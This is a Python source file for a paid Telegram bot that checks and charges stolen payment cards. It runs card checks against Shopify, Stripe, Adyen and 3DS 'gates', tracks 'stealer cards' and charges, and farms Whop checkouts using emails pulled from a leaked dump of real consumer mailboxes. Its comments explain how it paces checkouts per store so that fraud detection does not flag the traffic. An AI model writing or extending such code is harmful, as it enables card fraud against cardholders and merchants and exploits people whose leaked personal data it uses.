import asyncio
import collections
import html
import importlib.util
import io
import json
import logging
import math
import os
import queue
import random
import sys
import re
import shutil
import subprocess
import tempfile
import threading
import time

from aiogram import Bot, Dispatcher, executor, types
from aiogram.utils.exceptions import (
    MessageNotModified, MessageToEditNotFound, InvalidQueryID, RetryAfter,
)
from aiogram.contrib.fsm_storage.memory import MemoryStorage
from aiogram.dispatcher import FSMContext
from aiogram.dispatcher.filters.state import State, StatesGroup
from aiogram.dispatcher.middlewares import BaseMiddleware
from aiogram.dispatcher.handler import CancelHandler

from config import BOT_TOKEN, OWNER_ID, ALLOWED_GROUP, REQUIRED_CHANNEL, GROUP_JOIN_LINK, CHANNEL_JOIN_LINK
from proxy import get_user_proxies, add_user_proxy, remove_user_proxy, validate_proxy, format_proxy
from bin_lookup import lookup_bin_info
from credits import (
    get_settings, set_setting,
    create_order, get_order, update_order_status,
    is_spoiler_enabled, set_spoiler,
)
from database import (
    init_db, get_all_plans, get_plan, save_plan, delete_plan,
    generate_keys, redeem_key, get_premium, save_premium, delete_premium,
    get_all_premium, ensure_daily_reset, consume_check, consume_checks_bulk,
    has_checks_remaining, premium_payload_from_plan, KEY_PREFIX,
    record_charge, get_top_chargers, get_user_charges,
    db_get_setting, db_set_setting,
    save_stealer_card, get_stealer_cards, get_stealer_count,
    save_whop_checkout, claim_whop_checkout, mark_whop_checkout,
    count_live_whop_checkouts,
)
import whop as _whop_mod
_whop_mod.QUIET = True
from whop import run_checkout as wp_run_checkout, parse_card as wp_parse_card, parse_checkout as wp_parse_checkout, parse_proxy as wp_parse_proxy
from new_mail import MailCxMail

# whop/whop.py — standalone Whop account/business/checkout farmer. Cannot be
# imported normally: the top-level whop.py gate module owns the `whop` name
# (the whop/ dir has no __init__.py, so the file wins), so load by path.
_cwp_creator_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "whop", "whop.py")
_cwp_creator_spec = importlib.util.spec_from_file_location("cwp_creator", _cwp_creator_path)
cwp_creator = importlib.util.module_from_spec(_cwp_creator_spec)
_cwp_creator_spec.loader.exec_module(cwp_creator)

import concurrent.futures

# ── /wp email pool reader ───────────────────────────────────────────────────
# /wp email source: random lines from emails_pool.txt (real consumer mailboxes),
# read via random file offsets so the full dump is never loaded into memory.
# /cwp still uses MailCxMail (new_mail import) for its own flows.
_WP_EMAIL_DUMP = os.path.join(os.path.dirname(os.path.abspath(__file__)), "emails_pool.txt")
_wp_email_dump_size: int | None = None
_WP_EMAIL_RE = re.compile(r'[^@\s]+@[^@\s]+\.[^@\s]+')
# Bounded ring of the last emails we handed out — re-rolls on a hit so a
# 100-card batch doesn't get duplicate addresses on consecutive cards.
_RECENT_EMAILS: "collections.deque[str]" = collections.deque(maxlen=64)


def _random_dump_email(exclude: str | None = None) -> str | None:
    """Random email from the ULP dump (emails_pool.txt) via random file
    offsets. Returns None when the dump is missing/unreadable."""
    global _wp_email_dump_size
    try:
        if _wp_email_dump_size is None:
            _wp_email_dump_size = os.path.getsize(_WP_EMAIL_DUMP)
        for _ in range(5):
            with open(_WP_EMAIL_DUMP, 'rb') as f:
                f.seek(random.randint(0, max(0, _wp_email_dump_size - 200)))
                f.readline()  # discard partial line under seek point
                line = f.readline().decode('utf-8', 'ignore').strip()
            if (not _WP_EMAIL_RE.fullmatch(line)
                    or line == exclude
                    or line in _RECENT_EMAILS):
                continue
            _RECENT_EMAILS.append(line)
            return line
    except OSError:
        pass
    return None


# ── Per-store pacing ────────────────────────────────────────────────────────
# Fraud stack signal: N checkouts against the SAME seller within a few seconds
# (mass runs, parallel lanes) is bot-shaped traffic. Whop sellers get banned
# for it, so every lane reserves a slot per checkout (store) and waits its
# turn. Keyed by checkout id, lock-protected, shared across users.
_STORE_LAST_TS: dict[str, float] = {}
_STORE_PACE_LOCK = threading.Lock()
# min gap between two checkouts on the same store (seconds). Env-tunable.
_STORE_PACE_MIN = max(5.0, float(os.getenv('WP_STORE_PACE_MIN', '15')))
_STORE_PACE_MAX = max(_STORE_PACE_MIN, float(os.getenv('WP_STORE_PACE_MAX', '45')))
# a queued lane never waits longer than this for its reserved slot — beyond
# that it takes the slot immediately rather than starving behind a pile-up.
_STORE_PACE_WAIT_CAP = float(os.getenv('WP_STORE_PACE_WAIT_CAP', '75'))


def _pace_store_sync(checkout_id: str, sleep=time.sleep,
                     should_stop=None, log=None) -> None:
    """Reserve the next slot for `checkout_id` and sleep until it starts.

    The reservation is taken under the lock BEFORE sleeping, so concurrent
    lanes stack 15-45s apart instead of all firing at once. `sleep` is
    sliced so a user stop aborts the wait promptly."""
    if not checkout_id:
        return
    gap = random.uniform(_STORE_PACE_MIN, _STORE_PACE_MAX)
    now = time.time()
    with _STORE_PACE_LOCK:
        slot = max(now, _STORE_LAST_TS.get(checkout_id, 0.0) + gap)
        wait = slot - now
        if wait > _STORE_PACE_WAIT_CAP:
            # pile-up relief: take the slot now, accept tighter spacing
            slot = now
            wait = 0.0
        _STORE_LAST_TS[checkout_id] = slot
    if wait <= 0:
        return
    if log:
        log(f"Store pacing {wait:.0f}s (last checkout on this store too recent)")
    deadline = time.time() + wait
    while True:
        remaining = deadline - time.time()
        if remaining <= 0 or (should_stop and should_stop()):
            return
        sleep(min(remaining, 2.0))


# Heavy gate checks (Shopify/Stripe/Adyen/3DS/BIN) are blocking network calls run
# via asyncio.to_thread, so each one occupies a worker thread for its whole HTTP
# round-trip (seconds to minutes). Fast DB queries share the same pool, so if long
# gate checks fill it, DB and UI work starves behind them and the whole bot lags.
#
# Fix (mirrors jsxchk/Bot's balancer): a large I/O-bound thread pool, plus a global
# semaphore that caps concurrent *heavy* ops below the pool size. The gap between
# them (pool - heavy = 40 threads) is permanently reserved for fast DB/UI work, so
# it stays responsive even when every heavy slot is busy. 160 heavy slots covers
# 20 users x 8 workers fully in parallel; beyond that, checks queue (backpressure).
# Threads are created lazily and I/O-bound, and stacks are virtual (not resident),
# so a 200-thread pool costs only tens of MB of real memory in practice.
_THREAD_POOL_SIZE = int(os.getenv("THREAD_POOL_SIZE", "200"))
_HEAVY_MAX = int(os.getenv("HEAVY_MAX", "160"))

# Shared worker pool for all asyncio.to_thread calls. IMPORTANT: this must be
# installed on the loop that actually runs the bot (see _install_worker_pool),
# not on whatever loop happens to be current at import time — otherwise the bot
# silently falls back to asyncio's tiny default executor (~32 threads).
_WORKER_POOL = concurrent.futures.ThreadPoolExecutor(
    max_workers=_THREAD_POOL_SIZE, thread_name_prefix="worker"
)


def _install_worker_pool(loop: asyncio.AbstractEventLoop) -> None:
    loop.set_default_executor(_WORKER_POOL)


# Global concurrency limiter for heavy gate checks. Created lazily on first use so
# it binds to the running event loop.
_heavy_sem: asyncio.Semaphore | None = None


def _get_heavy_sem() -> asyncio.Semaphore:
    global _heavy_sem
    if _heavy_sem is None:
        _heavy_sem = asyncio.Semaphore(_HEAVY_MAX)
    return _heavy_sem


async def _heavy(func, *args, **kwargs):
    """Run a blocking gate-check function in a worker thread, bounded by the global
    heavy-op semaphore so long checks never starve DB/UI work of threads. No
    per-gate isolation — use `_heavy_gate(gate, ...)` for gate-tagged calls so
    one noisy gate cannot monopolise the global pool."""
    async with _get_heavy_sem():
        return await asyncio.to_thread(func, *args, **kwargs)


# ── Per-gate load balancer + user-cancel (ported from jsxchk/Bot) ────────────
# Two-tier caps: a per-gate semaphore *below* the global heavy semaphore.
# One saturated gate takes at most _DEFAULT_GATE_MAX slots; the rest of the
# global heavy pool stays available for other gates. st_bot's 40-thread
# fast-lane reserve for DB/UI still lives in the pool-vs-heavy gap.
_DEFAULT_GATE_MAX = int(os.getenv("GATE_MAX", "80"))
_GATE_MAX_OVERRIDES: dict[str, int] = {
    # tighten per gate if it needs stricter concurrency than default
    # example: "paypal": 3,
    "bin": 40,
}
_gate_sems: dict[str, asyncio.Semaphore] = {}
_user_tasks: dict[int, list[asyncio.Task]] = {}
_stop_events: dict[int, asyncio.Event] = {}


def _get_gate_sem(gate: str) -> asyncio.Semaphore:
    sem = _gate_sems.get(gate)
    if sem is None:
        limit = _GATE_MAX_OVERRIDES.get(gate, _DEFAULT_GATE_MAX)
        sem = asyncio.Semaphore(limit)
        _gate_sems[gate] = sem
    return sem


async def _heavy_gate(gate: str, func, *args, **kwargs):
    """Same as _heavy but adds a per-gate cap on top of the global cap. Acquires
    gate sem first so gate saturation queues quickly without holding a global
    slot; global sem still enforces the fast-lane reserve for DB/UI."""
    async with _get_gate_sem(gate):
        async with _get_heavy_sem():
            return await asyncio.to_thread(func, *args, **kwargs)


async def _safe_heavy(gate: str, func, *args, timeout: float = 120.0, **kwargs):
    """Bounded heavy call with hard timeout. Raises asyncio.TimeoutError on
    expiry — caller decides the error shape."""
    return await asyncio.wait_for(
        _heavy_gate(gate, func, *args, **kwargs),
        timeout=timeout,
    )


# Extra window a heavy run may spend WAITING for its gate/global slot before it
# counts as a timeout (see _heavy_gate_slotted).
_HEAVY_QUEUE_GRACE = float(os.getenv("HEAVY_QUEUE_GRACE", "300"))


async def _heavy_gate_slotted(gate: str, func, timeout: float, *args, **kwargs):
    """Like _heavy_gate, but `timeout` budgets the WORK only: the gate and global
    slots are taken first, so the clock starts once the worker actually has its
    slot. A plain wait_for counts saturation queueing against the run, so under
    load a run could be killed with "Timed out" and zero results while it was
    still queued. Raises asyncio.TimeoutError on expiry like _safe_heavy."""
    async def _slotted():
        async with _get_gate_sem(gate):
            async with _get_heavy_sem():
                return await asyncio.wait_for(
                    asyncio.to_thread(func, *args, **kwargs),
                    timeout=timeout,
                )

    return await asyncio.wait_for(_slotted(), timeout=timeout + _HEAVY_QUEUE_GRACE)


def init_user_check(uid: int) -> None:
    """Start a fresh cancellable batch for `uid`. Any prior in-flight batch for
    the same user is stopped first — user hitting the button twice must not
    leak old tasks."""
    evt = _stop_events.get(uid)
    if evt:
        evt.set()
    for t in _user_tasks.get(uid, []):
        if not t.done():
            t.cancel()
    _stop_events[uid] = asyncio.Event()
    _user_tasks[uid] = []


def request_stop(uid: int) -> None:
    evt = _stop_events.get(uid)
    if evt:
        evt.set()
    for t in _user_tasks.get(uid, []):
        if not t.done():
            t.cancel()


def is_stopped(uid: int) -> bool:
    evt = _stop_events.get(uid)
    return bool(evt and evt.is_set())


def cleanup_user_check(uid: int) -> bool:
    evt = _stop_events.pop(uid, None)
    _user_tasks.pop(uid, None)
    return bool(evt and evt.is_set())


async def gather_with_cancel(uid: int, coros):
    """Run coros concurrently under user `uid`'s cancel scope. return_exceptions
    keeps one failing task from taking the whole gather down."""
    tasks = [asyncio.create_task(c) for c in coros]
    _user_tasks[uid] = tasks
    try:
        return await asyncio.gather(*tasks, return_exceptions=True)
    finally:
        _user_tasks.pop(uid, None)


def _stop_button(tag: str, user_id: int) -> "types.InlineKeyboardMarkup":
    """Inline keyboard with a single Stop button. tag routes the callback to
    the right handler (informational only — the callback handler always calls
    the generic request_stop). Match tag stays in callback_data so a future
    per-command action can dispatch on it without changing the button."""
    return types.InlineKeyboardMarkup(inline_keyboard=[[
        {
            "text": "𝗦𝘁𝗼𝗽",
            "callback_data": f"stop:{tag}:{user_id}",
            "icon_custom_emoji_id": "4915853119839011973",
            "style": "danger",
        }
    ]])


async def stop_callback(callback_query: types.CallbackQuery):
    """Owner-only stop for /wp /ady /co in-flight runs. Callback data shape:
    stop:{tag}:{uid}."""
    data = callback_query.data or ""
    parts = data.split(":", 2)
    if len(parts) < 3 or not parts[2].isdigit():
        await callback_query.answer()
        return
    target_uid = int(parts[2])
    if callback_query.from_user.id != target_uid:
        await callback_query.answer("𝗡𝗼𝘁 𝘆𝗼𝘂𝗿 𝗰𝗵𝗲𝗰𝗸.", show_alert=True)
        return
    request_stop(target_uid)
    await callback_query.answer("𝗦𝘁𝗼𝗽𝗽𝗲𝗱 ✅", show_alert=False)

logging.basicConfig(
    level=logging.WARNING,
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
)
logger = logging.getLogger(__name__)
logger.setLevel(logging.INFO)
logging.getLogger("wp.go").setLevel(logging.INFO)

E_LOADING = '<tg-emoji emoji-id="5303040337059543238">⏳</tg-emoji>'
E_OK      = '<tg-emoji emoji-id="5260726538302660868">✅</tg-emoji>'
E_FAIL    = '<tg-emoji emoji-id="5260342697075416641">❌</tg-emoji>'
E_WARN    = '<tg-emoji emoji-id="5258165702707125574">⚠️</tg-emoji>'
E_BOLT    = '<tg-emoji emoji-id="5296587908906511469">⚡</tg-emoji>'
E_STAR    = '<tg-emoji emoji-id="5359719332542718652">⭐</tg-emoji>'
E_SPARKLE = '<tg-emoji emoji-id="5373346752671804066">✨</tg-emoji>'
E_CAPTCHA = '<tg-emoji emoji-id="5134452506935427991">🔒</tg-emoji>'
E_ARROW   = '<tg-emoji emoji-id="5296587908906511469">⚡</tg-emoji>'
SEP = "━━━━━━━━━━━━━━━━━━━━"

_NO_PLAN_MSG = (
    f"<b>𝗔𝗰𝗰𝗲𝘀𝘀 𝗗𝗲𝗻𝗶𝗲𝗱</b> {E_FAIL}\n"
    f"{SEP}\n\n"
    f"𝗬𝗼𝘂 𝗱𝗼𝗻'𝘁 𝗵𝗮𝘃𝗲 𝗮𝗻 𝗮𝗰𝘁𝗶𝘃𝗲 𝗽𝗹𝗮𝗻\n"
    f"𝗕𝘂𝘆 𝗮 𝗽𝗹𝗮𝗻 𝗳𝗿𝗼𝗺 @nullpie"
)


async def _require_plan(message: types.Message) -> bool:
    uid = message.from_user.id
    if uid == OWNER_ID:
        return True
    pdata = await asyncio.to_thread(get_premium, uid)
    if pdata and pdata.get("expiry", 0) > time.time():
        return True
    await message.reply(_NO_PLAN_MSG, parse_mode="HTML")
    return False


COUNTRY_FLAG_EMOJI_IDS = {
    "🇦🇨": "5195460876697635325", "🇦🇩": "5195013852206499725",
    "🇦🇪": "5197308485729030728", "🇦🇫": "5195062505596028018",
    "🏳": "5195231834681673179", "🇦🇬": "5197708153910758014",
    "🇦🇮": "5197409877021984812", "🇦🇱": "5195208229541413769",
    "🇦🇲": "5195310157705283727", "🇦🇴": "5195172156111095420",
    "🇦🇶": "5195260366149419186", "🇦🇷": "5197614867221087299",
    "🇦🇸": "5195044715841489171", "🇦🇹": "5197425450573402357",
    "🇦🇺": "5195232272768339588", "🇦🇼": "5197188020486313204",
    "🇦🇽": "5195232272768339587", "🇦🇿": "5195179556339747743",
    "🇧🇦": "5195078955320773137", "🇧🇧": "5195464072153304501",
    "🇧🇩": "5197350563523627799", "🇧🇪": "5195322784909134010",
    "🇧🇫": "5195144853003994206", "🇧🇬": "5195432813381321979",
    "🇧🇭": "5195447558004048541", "🇧🇮": "5195231826091738884",
    "🇧🇯": "5195283610512424823", "🇧🇱": "5197262598298436471",
    "🇧🇲": "5197180401214329283", "🇧🇳": "5195324614565201048",
    "🇧🇴": "5195286101593460436", "🇧🇶": "5197618401979172760",
    "🇧🇷": "5195172465348739235", "🇧🇸": "5197464620675138373",
    "🇧🇹": "5197162607164819300", "🇧🇻": "5195444134915115933",
    "🇧🇼": "5195230056565212258", "🇧🇾": "5197648075908218234",
    "🇧🇿": "5197470655104189125", "🇨🇦": "5195072731913161138",
    "🇨🇨": "5197586279918765502", "🇨🇩": "5197475091805408230",
    "🇨🇫": "5197205350679350409", "🇨🇬": "5197454952703754441",
    "🇨🇭": "5195415470303382714", "🇨🇮": "5195257071909505308",
    "🇨🇰": "5195233458179315545", "🇨🇱": "5194935662326877378",
    "🇨🇲": "5195165636350740083", "🇨🇳": "5195237641477459275",
    "🇨🇴": "5197336334296977844", "🇨🇵": "5194923443144919522",
    "🇨🇷": "5197164870612583978", "🇨🇺": "5197353561410800395",
    "🇨🇻": "5195001315196962775", "🇨🇼": "5195175458940944453",
    "🇨🇽": "5197257865244475855", "🇨🇾": "5195413206855615718",
    "🇨🇿": "5197584780975178286", "🇩🇪": "5194979964914534038",
    "🇩🇬": "5197349485486833392", "🇩🇯": "5197348291485929591",
    "🇩🇰": "5197373112101930300", "🇩🇲": "5197649686520956010",
    "🇩🇴": "5194906280455604706", "🇩🇿": "5197194875254113930",
    "🇪🇦": "5195081970387815916", "🇪🇨": "5194914440893469722",
    "🇪🇪": "5197504134374268925", "🇪🇬": "5195089039903988470",
    "🇪🇭": "5197555437758611504", "🇪🇷": "5197658289340452827",
    "🇪🇸": "5194925556268826012", "🇪🇹": "5197604898601992073",
    "🇪🇺": "5194962956844042606", "🇫🇮": "5197619535850537760",
    "🇫🇯": "5197212772382836119", "🇫🇰": "5195461031316459205",
    "🇫🇲": "5195034562538802297", "🇫🇴": "5197231988066520741",
    "🇫🇷": "5197436965380720614", "🇬🇦": "5197650304996250315",
    "🇬🇧": "5195387303907855292", "🇬🇩": "5197563598196473667",
    "🇬🇪": "5195310406813388746", "🇬🇫": "5195348528943108587",
    "🇬🇬": "5197360227200042969", "🇬🇭": "5197446684891711227",
    "🇬🇮": "5195362942853352532", "🇬🇱": "5197555283139791630",
    "🇬🇲": "5197628838749702635", "🇬🇳": "5195434780476344356",
    "🇬🇵": "5197697502391863864", "🇬🇶": "5197435943178504837",
    "🇬🇷": "5195058726024808656", "🇬🇸": "5195240020889338323",
    "🇬🇹": "5197484308805224036", "🇬🇺": "5197417668092662196",
    "🇬🇼": "5197660763241611147", "🇬🇾": "5197311384831954421",
    "🇭🇰": "5197655995827915555", "🇹🇼": "5195237641477459275",
    "🇭🇲": "5197261262563608808", "🇭🇳": "5197560222352179774",
    "🇭🇷": "5197532700201750032", "🇭🇹": "5197158728809350709",
    "🇭🇺": "5195069712551150491", "🇮🇨": "5197670791990248416",
    "🇮🇩": "5197396768781797308", "🇮🇪": "5194984234112026140",
    "🇮🇱": "5197500032680495933", "🇮🇲": "5197325665598212409",
    "🇮🇳": "5197491966731915895", "🇮🇴": "5195282502410862746",
    "🇮🇶": "5195179586404515327", "🇮🇷": "5195226444497719213",
    "🇮🇸": "5195186527071669031", "🇮🇹": "5194906392124755017",
    "🇯🇪": "5195093210317227298", "🇯🇲": "5197436797876994367",
    "🇯🇴": "5195130297359829518", "🇯🇵": "5195239273565033604",
    "🇰🇪": "5197592705189840818", "🇰🇬": "5195416913412394618",
    "🇰🇭": "5197259428612572336", "🇰🇮": "5197420111929053767",
    "🇰🇲": "5195079311803058275", "🇰🇳": "5195391293932473700",
    "🇰🇵": "5195365884905948773", "🇰🇷": "5195386608123151612",
    "🇰🇼": "5197452938364098269", "🇰🇾": "5197603021701282458",
    "🇰🇿": "5197550240848182536", "🇱🇦": "5195214916805491998",
    "🇱🇧": "5355034395101138554", "🇱🇨": "5197334775223845569",
    "🇱🇮": "5195129150603559090", "🇱🇰": "5197339912004732425",
    "🇱🇷": "5197453801652520992", "🇱🇸": "5197270226160357120",
    "🇱🇹": "5197199329135200917", "🇱🇺": "5197582633491534026",
    "🇱🇻": "5197660776126513741", "🇱🇾": "5195402624056200448",
    "🇲🇦": "5195216836655877724", "🇲🇨": "5195095246131728067",
    "🇲🇩": "5195333298989075133", "🇲🇪": "5197479953708384464",
    "🇲🇫": "5197568932545859283", "🇲🇬": "5197368542256730217",
    "🇲🇭": "5197411182692042902", "🇲🇰": "5194971456584321806",
    "🇲🇱": "5197345014425879205", "🇲🇲": "5195307808358172820",
    "🇲🇳": "5197200458711597945", "🇲🇴": "5195237641477459275",
    "🇲🇵": "5194924379447789298", "🇲🇶": "5197182845050719832",
    "🇲🇷": "5195267057708467510", "🇲🇸": "5197640718629244415",
    "🇲🇹": "5197160610005028109", "🇲🇺": "5197202541770738850",
    "🇲🇻": "5195222231134800010", "🇲🇼": "5195449499329267725",
    "🇲🇽": "5195114182642535134", "🇲🇾": "5195342571823466817",
    "🇲🇿": "5197636737194558962", "🇳🇦": "5195256981715190336",
    "🇳🇨": "5197166884952245360", "🇳🇪": "5195425486167113936",
    "🇳🇫": "5195048430988200281", "🇳🇬": "5197636720014690916",
    "🇳🇮": "5197231644469136958", "🇳🇱": "5197565079960192539",
    "🇳🇴": "5197195966175808470", "🇳🇵": "5195460060653847851",
    "🇳🇷": "5197624363393777607", "🇳🇺": "5197241475649274766",
    "🇳🇿": "5195050913479295286", "🇴🇲": "5197642617004789140",
    "🇵🇦": "5197540121905234892", "🇵🇪": "5197207034306527156",
    "🇵🇫": "5197535599304674597", "🇵🇬": "5194926694435161746",
    "🇵🇭": "5197321267551704215", "🇵🇰": "5194968729280088874",
    "🇵🇱": "5195264802850636770", "🇵🇲": "5197208773768284995",
    "🇵🇳": "5195256419074477533", "🇵🇷": "5197222513368666212",
    "🇵🇸": "5195231834681673179", "🇵🇹": "5195180514117454940",
    "🇵🇼": "5194985204774638769", "🇵🇾": "5195339427907404762",
    "🇶🇦": "5197155421684532609", "🇷🇪": "5197644094473535043",
    "🇺🇸": "5474446335744680905",
}

_BOT_DIR = os.path.dirname(os.path.abspath(__file__))


class ShopStates(StatesGroup):
    entering_txid = State()


class PlanEditStates(StatesGroup):
    waiting_field_value = State()
    waiting_add_line = State()


class ProxyStates(StatesGroup):
    waiting_add = State()
    waiting_remove = State()


PE = "planedit:"


# ── Welcome & Menu Text ───────────────────────────────────────────────────────

def _build_welcome_text(first_name: str, user_id: int) -> str:
    bot_on = get_settings().get("bot_enabled", True)
    status_emoji = '<tg-emoji emoji-id="5260726538302660868">🟢</tg-emoji>' if bot_on else '<tg-emoji emoji-id="5260342697075416641">🔴</tg-emoji>'
    status_label = "𝗢𝗡" if bot_on else "𝗢𝗙𝗙"
    return (
        f'<b>𝗛𝗲𝗹𝗹𝗼!</b> <a href="tg://user?id={user_id}">{first_name}</a> '
        f'<tg-emoji emoji-id="5373346752671804066">👋</tg-emoji>\n\n'
        f'<b>𝗬𝗼𝘂 𝗰𝗮𝗻 𝗰𝗵𝗲𝗰𝗸 𝘆𝗼𝘂𝗿 𝘀𝘁𝘂𝗳𝗳 𝗮𝘁 𝗵𝗶𝗴𝗵 𝘀𝗽𝗲𝗲𝗱 𝗮𝗻𝗱 𝘀𝗮𝗳𝗲𝗹𝘆 𝘁𝗵𝗿𝗼𝘂𝗴𝗵 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁</b> '
        f'<tg-emoji emoji-id="5303040337059543238">🤖</tg-emoji>\n\n'
        f'<b>𝗦𝘁𝗮𝘁𝘂𝘀</b> <tg-emoji emoji-id="5296587908906511469">📌</tg-emoji> {status_emoji} {status_label}\n'
        f'<b>𝗕𝗼𝘁 𝗗𝗲𝘃</b> <tg-emoji emoji-id="5296587908906511469">📌</tg-emoji> '
        f'<a href="https://t.me/nullpie">𝘅</a> <tg-emoji emoji-id="5249273776079640466">💻</tg-emoji>'
    )


# ── Inline Keyboards (raw dict — supports icon_custom_emoji_id) ──────────────

def _build_joined_menu_buttons(uid: int = 0) -> dict:
    rows = [
        [
            {
                "text": "𝗧𝗼𝗼𝗹𝘀",
                "callback_data": "joined_tools_menu",
                "style": "primary",
                "icon_custom_emoji_id": "5447611706496808621",
            },
        ],
        [
            {
                "text": "𝗣𝗿𝗼𝗳𝗶𝗹𝗲",
                "callback_data": "joined_account",
                "style": "primary",
                "icon_custom_emoji_id": "5260399854500191689",
            },
        ],
        [
            {
                "text": "𝗘𝘅𝗶𝘁",
                "callback_data": "exit_start",
                "style": "danger",
                "icon_custom_emoji_id": "4915853119839011973",
            },
        ],
    ]
    if uid == OWNER_ID:
        rows.insert(1, [
            {
                "text": "𝗢𝘄𝗻𝗲𝗿 𝗣𝗮𝗻𝗲𝗹",
                "callback_data": "owner_panel",
                "style": "success",
                "icon_custom_emoji_id": "5249273776079640466",
            },
        ])
    return {"inline_keyboard": rows}


back_button = {
    "inline_keyboard": [
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "style": "success",
                "icon_custom_emoji_id": "5445408306669582934",
            }
        ]
    ]
}

tools_menu_buttons = {
    "inline_keyboard": [
        [
            {
                "text": "𝗪𝗵𝗼𝗽 𝗛𝗶𝘁𝘁𝗲𝗿",
                "callback_data": "tools:whop",
                "style": "primary",
                "icon_custom_emoji_id": "5359719332542718652",
            },
        ],
        [
            {
                "text": "𝗞𝗶𝗹𝗹𝗲𝗿",
                "callback_data": "tools:killer",
                "style": "primary",
                "icon_custom_emoji_id": "5134452506935427991",
            },
        ],
        [
            {
                "text": "𝗖𝗺𝗱𝘀",
                "callback_data": "tools:cmds",
                "style": "primary",
                "icon_custom_emoji_id": "5258165702707125574",
            },
        ],
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "joined_back",
                "style": "success",
                "icon_custom_emoji_id": "5445408306669582934",
            }
        ]
    ]
}

tools_back_button = {
    "inline_keyboard": [
        [
            {
                "text": "𝗕𝗮𝗰𝗸",
                "callback_data": "tools:back",
                "style": "success",
                "icon_custom_emoji_id": "5445408306669582934",
            }
        ]
    ]
}


# ── Join Verification ─────────────────────────────────────────────────────────

_join_cache: dict[int, float] = {}
_JOIN_CACHE_TTL = 300


async def _user_joined_group_and_channel(bot, uid: int) -> bool:
    now = time.time()
    if uid in _join_cache and now - _join_cache[uid] < _JOIN_CACHE_TTL:
        return True
    try:
        # Parallel rounds: group + channel checks used to run sequentially, so a
        # cold-cache command waited 2 Telegram round-trips before any handler
        # ran. gather() cuts the join-gate latency in half.
        member_g, member_c = await asyncio.gather(
            bot.get_chat_member(ALLOWED_GROUP, uid),
            bot.get_chat_member(REQUIRED_CHANNEL, uid),
        )
        st_g = getattr(member_g, "status", "")
        is_member_g = st_g in ("member", "administrator", "creator", "restricted")
        st_c = getattr(member_c, "status", "")
        is_member_c = st_c in ("member", "administrator", "creator", "restricted")

        if is_member_g and is_member_c:
            _join_cache[uid] = now
            return True
        _join_cache.pop(uid, None)
        return False
    except Exception:
        return False


class JoinGuardMiddleware(BaseMiddleware):
    async def on_pre_process_message(self, message: types.Message, data: dict):
        if not message or not message.from_user:
            return
        uid = message.from_user.id

        if uid == OWNER_ID:
            return

        if message.chat.type != "private":
            return

        joined = await _user_joined_group_and_channel(message.bot, uid)
        if joined:
            return

        join_verify_button = {"inline_keyboard": [
            [{
                "text": "𝗝𝗼𝗶𝗻 𝗚𝗿𝗼𝘂𝗽",
                "url": GROUP_JOIN_LINK,
                "icon_custom_emoji_id": "5445163772706582819",
                "style": "primary",
            }],
            [{
                "text": "𝗝𝗼𝗶𝗻 𝗖𝗵𝗮𝗻𝗻𝗲𝗹",
                "url": CHANNEL_JOIN_LINK,
                "icon_custom_emoji_id": "5445163772706582819",
                "style": "primary",
            }],
            [{
                "text": "𝗩𝗲𝗿𝗶𝗳𝘆 𝗝𝗼𝗶𝗻",
                "callback_data": "verify_join",
                "icon_custom_emoji_id": "5445408306669582934",
                "style": "success",
            }],
        ]}

        await message.answer(
            f"<b>𝗔𝗰𝗰𝗲𝘀𝘀 𝗗𝗲𝗻𝗶𝗲𝗱</b> {E_FAIL}\n"
            f"{SEP}\n\n"
            f"<b>𝗬𝗼𝘂 𝗺𝘂𝘀𝘁 𝗷𝗼𝗶𝗻 𝗴𝗿𝗼𝘂𝗽 + 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗯𝗲𝗳𝗼𝗿𝗲 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗲 𝗯𝗼𝘁</b>\n\n"
            f"{E_BOLT} 𝗝𝗼𝗶𝗻 𝗚𝗿𝗼𝘂𝗽 & 𝗖𝗵𝗮𝗻𝗻𝗲𝗹\n"
            f"{E_OK} 𝗣𝗿𝗲𝘀𝘀 𝗩𝗲𝗿𝗶𝗳𝘆",
            parse_mode="HTML",
            reply_markup=join_verify_button,
        )
        raise CancelHandler()

    async def on_pre_process_callback_query(self, callback_query: types.CallbackQuery, data: dict):
        if not callback_query.from_user:
            return
        uid = callback_query.from_user.id

        if uid == OWNER_ID:
            return

        cq_data = callback_query.data or ""
        if cq_data == "verify_join":
            return

        msg = callback_query.message
        if not msg or not msg.chat or msg.chat.type != "private":
            return

        joined = await _user_joined_group_and_channel(callback_query.bot, uid)
        if joined:
            return

        await callback_query.answer("𝗝𝗼𝗶𝗻 𝗴𝗿𝗼𝘂𝗽 + 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗳𝗶𝗿𝘀𝘁 ❌", show_alert=True)
        raise CancelHandler()


async def verify_join_callback(call: types.CallbackQuery):
    uid = call.from_user.id
    joined = await _user_joined_group_and_channel(call.bot, uid)

    if joined:
        await call.answer("𝗩𝗲𝗿𝗶𝗳𝗶𝗲𝗱 ✅", show_alert=True)
        first_name = html.escape(call.from_user.first_name or "User")
        await call.message.edit_text(
            _build_welcome_text(first_name, uid),
            parse_mode="HTML",
            reply_markup=_build_joined_menu_buttons(uid),
            disable_web_page_preview=True,
        )
    else:
        await call.answer("𝗝𝗼𝗶𝗻 𝗴𝗿𝗼𝘂𝗽 + 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗳𝗶𝗿𝘀𝘁 ❌", show_alert=True)


# ── Handlers ──────────────────────────────────────────────────────────────────

async def start_handler(message: types.Message):
    uid = message.from_user.id
    first_name = html.escape(message.from_user.first_name or "User")
    await message.reply(
        _build_welcome_text(first_name, uid),
        parse_mode="HTML",
        reply_markup=_build_joined_menu_buttons(uid),
        disable_web_page_preview=True,
    )


async def callback_tools_menu(call: types.CallbackQuery):
    await call.answer("𝗧𝗼𝗼𝗹𝘀 ✅", show_alert=False)
    text = (
        f'<b>𝗧𝗼𝗼𝗹𝘀</b> <tg-emoji emoji-id="5447611706496808621">🛠</tg-emoji>\n'
        f'{SEP}\n\n'
        f'𝗦𝗲𝗹𝗲𝗰𝘁 𝗮 𝘁𝗼𝗼𝗹 𝗯𝗲𝗹𝗼𝘄.'
    )
    await call.message.edit_text(
        text,
        parse_mode="HTML",
        reply_markup=tools_menu_buttons,
        disable_web_page_preview=True,
    )


